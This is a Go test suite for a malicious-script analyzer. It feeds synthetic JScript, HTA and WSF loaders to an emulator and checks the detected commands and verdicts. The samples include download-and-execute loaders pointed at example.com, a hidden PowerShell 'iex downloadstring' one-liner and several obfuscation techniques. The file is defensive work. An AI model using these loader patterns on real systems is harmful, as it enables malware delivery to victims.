package maldoctrace

import (
	"archive/zip"
	"bytes"
	"context"
	"encoding/base64"
	"strings"
	"testing"
	"time"

	"github.com/debugactiveprocess/MaldocTrace/report"
	"github.com/debugactiveprocess/MaldocTrace/vba/runtime"
)

// Synthetic JScript loaders, one per technique of the roadmap's JScript
// section. Hosts are reserved example names.

func jsReport(t *testing.T, name, src string) *report.Report {
	t.Helper()
	r := AnalyzeFromBytes(context.Background(), []byte(src), name, Options{})
	if r.Status == "failed" {
		t.Fatalf("analysis failed: %+v", r.Diagnostics)
	}
	return r
}

func hasEvent(r *report.Report, typ, sub string) bool {
	for _, e := range r.Events {
		if e.Type == typ && strings.Contains(strings.Join(e.Resolved, "\n"), sub) {
			return true
		}
	}
	for _, c := range r.Children {
		if hasEvent(c.Report, typ, sub) {
			return true
		}
	}
	return false
}

func payloadWith(r *report.Report, sub string) *report.DecodedPayload {
	for i := range r.DecodedPayloads {
		if strings.Contains(r.DecodedPayloads[i].Content, sub) {
			return &r.DecodedPayloads[i]
		}
	}
	for _, c := range r.Children {
		if p := payloadWith(c.Report, sub); p != nil {
			return p
		}
	}
	return nil
}

func TestJScriptDownloadAndRun(t *testing.T) {
	src := `// loader
var url = "http://example.com/files/update.exe";
var http = new ActiveXObject("MSXML2.XMLHTTP");
http.open("GET", url, false);
http.send();
if (http.status == 200) {
    var stream = new ActiveXObject("ADODB.Stream");
    stream.Open();
    stream.Type = 1;
    stream.Write(http.responseBody);
    stream.Position = 0;
    var shell = new ActiveXObject("WScript.Shell");
    var target = shell.ExpandEnvironmentStrings("%TEMP%") + "\\update.exe";
    stream.SaveToFile(target, 2);
    stream.Close();
    shell.Run(target, 0, false);
}
`
	r := jsReport(t, "loader.js", src)
	if r.Format != "jscript" {
		t.Errorf("format = %q", r.Format)
	}
	if !hasCommand(r, `%TEMP%\update.exe`) {
		t.Fatalf("commands %v diags %+v", allCommands(r), r.Diagnostics)
	}
	if _, ok := iocValues(r, "url")["http://example.com/files/update.exe"]; !ok {
		t.Errorf("url indicator missing: %+v", r.Indicators)
	}
	if !hasEvent(r, "http_open", "GET http://example.com/files/update.exe") || !hasEvent(r, "create_object", "ADODB.Stream") {
		t.Errorf("events missing: %+v", r.Events)
	}
	if r.Verdict != "malicious" {
		t.Errorf("verdict = %s (%d): %v", r.Verdict, r.RiskScore, r.VerdictReasons)
	}
	if len(r.Events) == 0 || r.Events[0].Line == 0 || r.Events[0].Module != "Script" {
		t.Errorf("first event has no location: %+v", r.Events[0])
	}
	for _, d := range r.Diagnostics {
		if d.Stage == "parse" {
			t.Errorf("the file was parsed as VBA: %+v", d)
		}
	}
}

func TestJScriptStringBuilding(t *testing.T) {
	// The command is assembled from char codes, an array join, a replace
	// and a reversed string.
	src := `function dec(a) { var s = ""; for (var i = 0; i < a.length; i++) s += String.fromCharCode(a[i] ^ 7); return s; }
var prog = dec([119, 104, 112, 98, 117, 116, 111, 98, 107, 107]);
var args = ["-nop", "-w", "hidden", "-c"].join(" ");
var body = "iZZex (ZZnew-object net.webclient).downloadstring('http://example.org/a')".replace(/ZZ/g, "");
var obj = "llehS.tpircSW".split("").reverse().join("");
new ActiveXObject(obj).Run(prog + " " + args + " \"" + body + "\"", 0);
`
	r := jsReport(t, "build.js", src)
	if !hasCommand(r, `powershell -nop -w hidden -c "iex (new-object net.webclient).downloadstring('http://example.org/a')"`) {
		t.Fatalf("commands %v diags %+v", allCommands(r), r.Diagnostics)
	}
	if _, ok := iocValues(r, "url")["http://example.org/a"]; !ok {
		t.Errorf("url indicator missing: %+v", r.Indicators)
	}
}

func TestJScriptEvalDecodedString(t *testing.T) {
	inner := `var s = new ActiveXObject("WScript.Shell"); s.Run("cmd /c echo from-eval", 0);`
	var codes []string
	for _, c := range []byte(inner) {
		codes = append(codes, strings.TrimSpace(strings.Repeat(" ", 0)+itoaTest(int(c)+3)))
	}
	src := "var d = [" + strings.Join(codes, ",") + "];\nvar code = \"\";\nfor (var i = 0; i < d.length; i++) { code += String.fromCharCode(d[i] - 3); }\neval(code);\neval(\"1 + 1\");\n"
	r := jsReport(t, "evald.js", src)
	if !hasCommand(r, "cmd /c echo from-eval") {
		t.Fatalf("commands %v diags %+v", allCommands(r), r.Diagnostics)
	}
	p := payloadWith(r, "from-eval")
	if p == nil || p.Language != "JScript" || p.Status != "decoded" || !strings.Contains(p.Kind, "eval") {
		t.Fatalf("eval code not reported as a payload: %+v", r.DecodedPayloads)
	}
	if len(r.ScriptCalls) != 1 || r.ScriptCalls[0].Execution != "emulated" || r.ScriptCalls[0].Engine != "JScript eval" {
		t.Fatalf("script calls: %+v", r.ScriptCalls)
	}
	if payloadWith(r, "1 + 1") != nil {
		t.Error("a trivial eval was reported as a payload")
	}
}

func itoaTest(n int) string {
	if n == 0 {
		return "0"
	}
	s := ""
	for ; n > 0; n /= 10 {
		s = string(rune('0'+n%10)) + s
	}
	return s
}

func TestJScriptFunctionConstructor(t *testing.T) {
	src := `var parts = ["return new ActiveXObject('WScr", "ipt.Shell').Run(c", "md, 0)"];
var run = new Function("cmd", parts.join(""));
run("cmd /c echo from-function");
var also = Function("a", "b", "return a + b");
if (also(2, 3) == 5) run("cmd /c echo second-call");
`
	r := jsReport(t, "fn.js", src)
	if !hasCommand(r, "cmd /c echo from-function") || !hasCommand(r, "cmd /c echo second-call") {
		t.Fatalf("commands %v diags %+v", allCommands(r), r.Diagnostics)
	}
	if p := payloadWith(r, "ipt.Shell').Run(cmd, 0)"); p == nil || !strings.Contains(p.Kind, "Function") {
		t.Fatalf("Function body not reported: %+v", r.DecodedPayloads)
	}
}

func TestJScriptConditionalCompilation(t *testing.T) {
	// The payload only exists for the JScript engine: other JavaScript
	// engines see a comment.
	src := `var cmd = "cmd /c echo not-jscript";
/*@cc_on
  @if (@_jscript_version >= 5)
    cmd = "cmd /c echo is-jscript";
  @else
    cmd = "cmd /c echo old-engine";
  @end
@*/
var isIE = /*@cc_on!@*/false;
if (isIE) new ActiveXObject("WScript.Shell").Run(cmd, 0);
`
	r := jsReport(t, "cc.js", src)
	if !hasCommand(r, "cmd /c echo is-jscript") || hasCommand(r, "not-jscript") || hasCommand(r, "old-engine") {
		t.Fatalf("commands %v diags %+v", allCommands(r), r.Diagnostics)
	}
}

func TestJScriptEnumerator(t *testing.T) {
	src := `var wmi = GetObject("winmgmts:\\\\.\\root\\cimv2");
var n = 0, caption = "";
for (var e = new Enumerator(wmi.ExecQuery("SELECT * FROM Win32_OperatingSystem")); !e.atEnd(); e.moveNext()) {
    caption = e.item().Caption; n++;
}
var fso = new ActiveXObject("Scripting.FileSystemObject");
var f = fso.CreateTextFile("C:\\Users\\Public\\note.txt", true);
f.Write("x"); f.Close();
var files = 0;
for (var fe = new Enumerator(fso.GetFolder("C:\\Users\\Public").Files); !fe.atEnd(); fe.moveNext()) { files++; }
new ActiveXObject("WScript.Shell").Run("cmd /c echo os=" + n + " files-seen", 0);
`
	r := jsReport(t, "enum.js", src)
	if !hasCommand(r, "cmd /c echo os=1 files-seen") {
		t.Fatalf("commands %v diags %+v", allCommands(r), r.Diagnostics)
	}
	if !hasEvent(r, "get_object", "winmgmts:") {
		t.Errorf("no get_object event")
	}
}

func TestHTAWithJScript(t *testing.T) {
	src := `<html><head><title>Invoice</title>
<HTA:APPLICATION ID="app" WINDOWSTATE="minimize" SHOWINTASKBAR="no"/>
<script language="JScript">
window.resizeTo(0, 0);
window.moveTo(-2000, -2000);
function go() {
    var sh = new ActiveXObject("WScript.Shell");
    sh.Run("powershell -w hidden -c iwr http://example.com/p.ps1 -OutFile $env:TEMP\\p.ps1", 0);
    document.write("<script>new ActiveXObject('WScript.Shell').Run('cmd /c echo writ" + "ten-script')</scr" + "ipt>");
    setTimeout(function () { sh.Run("cmd /c echo from-timer", 0); window.close(); }, 1000);
}
</script></head>
<body onload="go()"><p>Loading...</p></body></html>
`
	r := jsReport(t, "invoice.hta", src)
	if r.Format != "hta" {
		t.Errorf("format = %q", r.Format)
	}
	for _, want := range []string{"iwr http://example.com/p.ps1", "cmd /c echo written-script", "cmd /c echo from-timer"} {
		if !hasCommand(r, want) {
			t.Fatalf("missing %q: commands %v diags %+v", want, allCommands(r), r.Diagnostics)
		}
	}
	if payloadWith(r, "written-script") == nil {
		t.Errorf("document.write output not reported: %+v", r.DecodedPayloads)
	}
	// The event line is the line in the file, not in the script block.
	for _, e := range r.Events {
		if e.Type == "wscript_shell_run" && strings.Contains(e.Resolved[0], "iwr") && e.Line != 8 {
			t.Errorf("line = %d, want 8", e.Line)
		}
	}
}

func TestWSFMixedLanguages(t *testing.T) {
	src := `<?xml version="1.0"?>
<package><job id="main">
<script language="VBScript"><![CDATA[
Set sh = CreateObject("WScript.Shell")
sh.Run "cmd /c echo from-vbscript", 0
]]></script>
<script language="JScript"><![CDATA[
var sh2 = new ActiveXObject("WScript.Shell");
sh2.Run("cmd /c echo from-jscript " + WScript.ScriptName.length, 0);
]]></script>
<script language="PerlScript">print "ignored";</script>
</job></package>
`
	r := jsReport(t, "mixed.wsf", src)
	if r.Format != "wsf" {
		t.Errorf("format = %q", r.Format)
	}
	if !hasCommand(r, "cmd /c echo from-vbscript") || !hasCommand(r, "cmd /c echo from-jscript") {
		t.Fatalf("commands %v diags %+v", allCommands(r), r.Diagnostics)
	}
	// The VBScript block comes first, so it runs first.
	cmds := allCommands(r)
	if !strings.Contains(cmds[0], "from-vbscript") {
		t.Errorf("order: %v", cmds)
	}
}

func TestVBScriptWritesAndLaunchesJScript(t *testing.T) {
	src := "Set fso = CreateObject(\"Scripting.FileSystemObject\")\r\n" +
		"p = \"C:\\Users\\Public\\stage2.js\"\r\n" +
		"Set f = fso.CreateTextFile(p, True)\r\n" +
		"f.WriteLine \"var a = WScript.Arguments;\"\r\n" +
		"f.WriteLine \"new ActiveXObject('WScript.Shell').Run('cmd /c echo stage2 ' + a(0), 0);\"\r\n" +
		"f.Close\r\n" +
		"CreateObject(\"WScript.Shell\").Run \"wscript.exe //B \" & p & \" token\", 0\r\n"
	r := jsReport(t, "stage1.vbs", src)
	if !hasCommand(r, "cmd /c echo stage2 token") {
		t.Fatalf("commands %v diags %+v children %d", allCommands(r), r.Diagnostics, len(r.Children))
	}
	if len(r.Children) != 1 || r.Children[0].Source != "script_stage" || r.Children[0].Report.Format != "jscript" {
		t.Fatalf("children: %+v", r.Children)
	}
}

func TestJScriptWritesAndLaunchesVBScript(t *testing.T) {
	src := `var fso = new ActiveXObject("Scripting.FileSystemObject");
var p = "C:\\Users\\Public\\stage2.vbs";
var f = fso.CreateTextFile(p, true);
f.WriteLine('CreateObject("WScript.Shell").Run "cmd /c echo vbs-stage " & WScript.Arguments(0), 0');
f.Close();
new ActiveXObject("WScript.Shell").Run("cscript //nologo " + p + " arg1", 0, true);
`
	r := jsReport(t, "stage1.js", src)
	if !hasCommand(r, "cmd /c echo vbs-stage arg1") {
		t.Fatalf("commands %v diags %+v children %d", allCommands(r), r.Diagnostics, len(r.Children))
	}
	if len(r.Children) != 1 || r.Children[0].Report.Format != "vbscript" {
		t.Fatalf("children: %+v", r.Children)
	}
}

func TestJScriptObfuscatorIO(t *testing.T) {
	// An obfuscator.io string array, rotated at start-up until a checksum
	// over its entries matches. The static resolver still rewrites the
	// script, and the interpreter runs it: the command is recovered once.
	src := "function _0x4e2c(){var _0x1f=['WScript.Shell','cmd\\x20/c\\x20echo\\x20obf-io','Run','7abc'];_0x4e2c=function(){return _0x1f;};return _0x4e2c();}\n" +
		"function _0x3a1b(_0x11,_0x22){_0x11=_0x11-0x1a0;var _0x33=_0x4e2c();var _0x44=_0x33[_0x11];return _0x44;}\n" +
		"(function(_0xa1,_0xb1){var _0xc1=_0x3a1b,_0xd1=_0xa1();while(!![]){try{var _0xe1=parseInt(_0xc1(0x1a1))/0x1;if(_0xe1===_0xb1)break;else _0xd1['push'](_0xd1['shift']());}catch(_0xf1){_0xd1['push'](_0xd1['shift']());}}}(_0x4e2c,0x7));\n" +
		"var _0x51=_0x3a1b;var sh=new ActiveXObject(_0x51(0x1a2));sh[_0x51(0x1a0)](_0x51(0x1a3),0x0);\n"
	r := jsReport(t, "obf.js", src)
	if !hasCommand(r, "cmd /c echo obf-io") {
		t.Fatalf("commands %v diags %+v", allCommands(r), r.Diagnostics)
	}
	n := 0
	for _, p := range r.DecodedPayloads {
		if strings.Contains(p.Kind, "obfuscator.io") {
			n++
		}
	}
	if n != 1 {
		t.Errorf("obfuscator.io payloads = %d, want 1: %+v", n, r.DecodedPayloads)
	}
	n = 0
	for _, c := range allCommands(r) {
		if strings.Contains(c, "obf-io") {
			n++
		}
	}
	if n != 1 {
		t.Errorf("the command was reported %d times: %v", n, allCommands(r))
	}
}

// scrEncode is the Script Encoder, for test inputs (the decoder is checked
// against the real encoder's output in TestDecodeScriptEncoder).
func scrEncode(plain string) string {
	var b strings.Builder
	idx := 0
	for i := 0; i < len(plain); i++ {
		c := plain[i]
		switch {
		case c >= 128:
			b.WriteByte(c)
			continue
		case c == '\n':
			b.WriteString("@&")
		case c == '\r':
			b.WriteString("@#")
		case c == '<':
			b.WriteString("@!")
		case c == '>':
			b.WriteString("@*")
		case c == '@':
			b.WriteString("@$")
		case c == 9:
			b.WriteByte(scrEncTables[scrEncPick[idx%64]-'0'][0])
		case c >= 32:
			b.WriteByte(scrEncTables[scrEncPick[idx%64]-'0'][c-31])
		default:
			b.WriteByte(c)
		}
		idx++
	}
	body := b.String()
	n := len(body)
	head := base64.StdEncoding.EncodeToString([]byte{byte(n), byte(n >> 8), byte(n >> 16), byte(n >> 24)})
	return "#@~^" + head + body + "AAAAAA==^#~@"
}

func TestEncodedScripts(t *testing.T) {
	js := scrEncode("var sh = new ActiveXObject(\"WScript.Shell\");\r\nif (1 < 2 && 3 > 2) sh.Run(\"cmd /c echo encoded-js user@example.com\", 0);\r\n")
	r := jsReport(t, "enc.jse", js)
	if r.Format != "jscript" || !hasCommand(r, "cmd /c echo encoded-js") {
		t.Fatalf("jse: format %s commands %v diags %+v", r.Format, allCommands(r), r.Diagnostics)
	}
	if p := payloadWith(r, "encoded-js"); p == nil || p.Encoding[0] != "Script Encoder" {
		t.Errorf("decoded source not reported: %+v", r.DecodedPayloads)
	}
	vbs := scrEncode("Set sh = CreateObject(\"WScript.Shell\")\r\nsh.Run \"cmd /c echo encoded-vbs\", 0\r\n")
	r = jsReport(t, "enc.vbe", vbs)
	if !hasCommand(r, "cmd /c echo encoded-vbs") {
		t.Fatalf("vbe: commands %v diags %+v", allCommands(r), r.Diagnostics)
	}
	// An encoded block inside an HTA.
	hta := "<html><hta:application/><script language=\"JScript.Encode\">" + scrEncode("new ActiveXObject('WScript.Shell').Run('cmd /c echo encoded-block', 0);") + "</script></html>"
	r = jsReport(t, "enc.hta", hta)
	if !hasCommand(r, "cmd /c echo encoded-block") {
		t.Fatalf("hta: commands %v diags %+v", allCommands(r), r.Diagnostics)
	}
}

func TestJScriptInArchive(t *testing.T) {
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	w, _ := zw.Create("invoice.js")
	w.Write([]byte("var s = new ActiveXObject('WScript.Shell');\ns.Run('cmd /c echo from-zip', 0);\n"))
	zw.Close()
	r := AnalyzeFromBytes(context.Background(), buf.Bytes(), "invoice.zip", Options{})
	if !hasCommand(r, "cmd /c echo from-zip") {
		t.Fatalf("commands %v diags %+v children %d", allCommands(r), r.Diagnostics, len(r.Children))
	}
	found := false
	for _, c := range r.Children {
		if c.Source == "script_emulation" && c.Report.Format == "jscript" {
			found = true
		}
	}
	if !found {
		t.Errorf("no JScript child report: %+v", r.Children)
	}
	if r.Verdict != "malicious" {
		t.Errorf("verdict = %s", r.Verdict)
	}
}

func TestAnalyzeJScriptEntryPoint(t *testing.T) {
	r := AnalyzeJScript(context.Background(), `WScript.CreateObject("WScript.Shell").Run("cmd /c echo direct", 0);`, "x.js", Options{})
	if r.Format != "jscript" || r.Macros != "absent" || !hasCommand(r, "cmd /c echo direct") || r.Verdict != "malicious" {
		t.Fatalf("format %s macros %s verdict %s commands %v", r.Format, r.Macros, r.Verdict, allCommands(r))
	}
	// A script with nothing in it is not flagged.
	r = AnalyzeJScript(context.Background(), "var a = 1 + 2;\nfunction f(x) { return x * 2; }\nf(a);\n", "calc.js", Options{})
	if r.Verdict != "clean" || r.Status != "complete" {
		t.Fatalf("benign script: verdict %s status %s diags %+v", r.Verdict, r.Status, r.Diagnostics)
	}
}

func TestJScriptLimits(t *testing.T) {
	// A loop that never ends stops at the step budget: the report is
	// partial, with what ran before the loop kept.
	opts := Options{}
	opts.fill()
	opts.RuntimeLimits.MaxSteps = 20000
	opts.RuntimeLimits.FixedSteps = true
	r := AnalyzeFromBytes(context.Background(), []byte("new ActiveXObject('WScript.Shell').Run('cmd /c echo before-loop', 0);\nwhile (true) { var x = 1; }\n"), "spin.js", opts)
	if r.Status != "partial" || !hasCommand(r, "cmd /c echo before-loop") || !hasDiag(diagMessages(r), runtime.StepBudgetNote) {
		t.Fatalf("status %s commands %v diags %v", r.Status, allCommands(r), diagMessages(r))
	}
	// Memory: a string doubled without end is stopped and named in
	// limits_hit; the script's own catch block sees the error.
	r = AnalyzeJScript(context.Background(), "var s = 'xxxxxxxxxxxxxxxx';\ntry { while (true) s += s; } catch (e) { new ActiveXObject('WScript.Shell').Run('cmd /c echo recovered', 0); }\n", "grow.js", Options{})
	if len(r.LimitsHit) == 0 || !hasCommand(r, "cmd /c echo recovered") || r.Status != "partial" {
		t.Fatalf("status %s limits %v commands %v diags %v", r.Status, r.LimitsHit, allCommands(r), diagMessages(r))
	}
	// Unbounded recursion without a catch block ends the script, not the
	// analysis.
	r = AnalyzeJScript(context.Background(), "function f(n) { return f(n + 1) + 1; }\nf(0);\n", "deep.js", Options{})
	if r.Status == "failed" {
		t.Fatalf("recursion failed the analysis: %v", diagMessages(r))
	}
	// A cancelled context stops the run.
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	r = AnalyzeJScript(ctx, "while (true) {}\n", "cancel.js", Options{})
	if r.Status != "timeout" {
		t.Fatalf("cancelled run: status %s", r.Status)
	}
}

func TestScriptFileDetection(t *testing.T) {
	js := "var x = new ActiveXObject('WScript.Shell');\ntry { x.Run('calc'); } catch (e) {}\n"
	vbs := "Dim x\r\nSet x = CreateObject(\"WScript.Shell\")\r\nx.Run \"calc\"\r\n"
	vba := "Sub AutoOpen()\r\n    Dim x As String\r\n    x = \"a\"\r\nEnd Sub\r\n"
	htaVBS := "<html><hta:application/><script language=\"VBScript\">\r\nCreateObject(\"WScript.Shell\").Run \"calc\"\r\n</script></html>"
	page := "<html><body><script>var a = document.getElementById('x'); a.innerHTML = 'hi';</script></body></html>"
	cases := []struct {
		name, text string
		want       bool
	}{
		{"a.js", js, true}, {"a.jse", js, true}, {"noext", js, true}, {"a.txt", js, true},
		{"a.vbs", vbs, false}, {"noext", vbs, false}, {"a.bas", vba, false}, {"noext", vba, false},
		{"a.vbs", js, false}, // the extension decides which engine runs it
		{"a.hta", htaVBS, false}, {"page.html", page, false},
		{"a.hta", strings.Replace(htaVBS, "VBScript", "JScript", 1), true},
	}
	for _, c := range cases {
		if got := detectScriptRun(c.name, c.text) != nil; got != c.want {
			t.Errorf("detectScriptRun(%s, %.30q) = %v, want %v", c.name, c.text, got, c.want)
		}
	}
}

// A loader that tests the downloaded text before writing and running it
// goes on: the response is not fetched, but it is not empty either.
func TestJScriptDownloadedTextIsNotEmpty(t *testing.T) {
	src := `function get(url) {
    var http = new ActiveXObject("MSXML2.XMLHTTP");
    http.open("GET", url, false);
    http.send();
    return http.status === 200 ? http.responseText : null;
}
var text = get("http://example.com/stage.ps1");
if (text) {
    var fso = new ActiveXObject("Scripting.FileSystemObject");
    var path = "C:\\Users\\Public\\stage.ps1";
    var f = fso.CreateTextFile(path, true);
    f.Write(text);
    f.Close();
    new ActiveXObject("WScript.Shell").Run('powershell.exe -ExecutionPolicy Bypass -file "' + path + '"', 0, true);
}
`
	r := jsReport(t, "loader.js", src)
	if !hasCommand(r, `-file "C:\Users\Public\stage.ps1"`) {
		t.Fatalf("commands %v diags %+v", allCommands(r), r.Diagnostics)
	}
	if r.Verdict != "malicious" {
		t.Errorf("verdict = %s: %v", r.Verdict, r.VerdictReasons)
	}
}

// A script written for another JavaScript host, whose decoder needs an
// object JScript does not have and whose loop catches the error and tries
// again, stops at once instead of running until the time limit.
func TestJScriptLoopOnMissingHostObject(t *testing.T) {
	src := `var list = ["a", "b", "c"];
function decode(s) { return new TextDecoder().decode(new Uint8Array([1, 2])); }
while (true) {
    try {
        if (decode(list[0]) === "x") break;
        list.push(list.shift());
    } catch (e) {
        list.push(list.shift());
    }
}
`
	start := time.Now()
	r := jsReport(t, "other-host.js", src)
	if d := time.Since(start); d > 20*time.Second {
		t.Errorf("took %s", d)
	}
	if r.Status != "partial" {
		t.Errorf("status = %s", r.Status)
	}
	found := false
	for _, d := range r.Diagnostics {
		if strings.Contains(d.Message, "targets another JavaScript host") {
			found = true
		}
	}
	if !found {
		t.Errorf("no diagnostic: %+v", r.Diagnostics)
	}
	if r.Verdict == "clean" {
		t.Errorf("a script that could not run is not clean: %v", r.VerdictReasons)
	}
}
